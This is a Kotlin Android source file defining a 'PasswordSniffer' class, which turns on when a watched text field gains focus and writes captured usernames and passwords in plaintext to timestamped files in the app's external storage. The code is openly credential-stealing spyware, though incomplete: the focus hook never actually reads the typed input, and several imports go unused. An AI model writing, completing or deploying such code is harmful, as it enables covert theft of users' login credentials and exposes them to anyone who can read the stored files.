package com.luiz.eightpt8

import android.content.Context
import android.view.View
import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputConnection
import android.widget.EditText
import java.io.File
import java.io.FileWriter

class PasswordSniffer(private val context: Context) {
    private var passwordLogFile: File? = null
    private var isSniffing = false
    private var currentEditText: EditText? = null

    fun startSniffing() {
        val logDir = File(context.getExternalFilesDir(null), "passwords")
        logDir.mkdirs()
        passwordLogFile = File(logDir, "passwords_${System.currentTimeMillis()}.txt")
        isSniffing = true
    }

    fun stopSniffing() {
        isSniffing = false
        currentEditText = null
    }

    fun logPassword(username: String, password: String) {
        if (isSniffing && passwordLogFile != null) {
            val writer = FileWriter(passwordLogFile, true)
            writer.write("User: $username\nPassword: $password\n---\n")
            writer.close()
        }
    }

    fun getPasswords(): File? {
        return passwordLogFile
    }

    // Hook into EditText to capture password input
    fun hookEditText(editText: EditText) {
        currentEditText = editText
        editText.setOnFocusChangeListener { v, hasFocus ->
            if (hasFocus) {
                // Password field is focused, start sniffing
                startSniffing()
            } else {
                // Password field is unfocused, stop sniffing
                stopSniffing()
            }
        }
    }
}
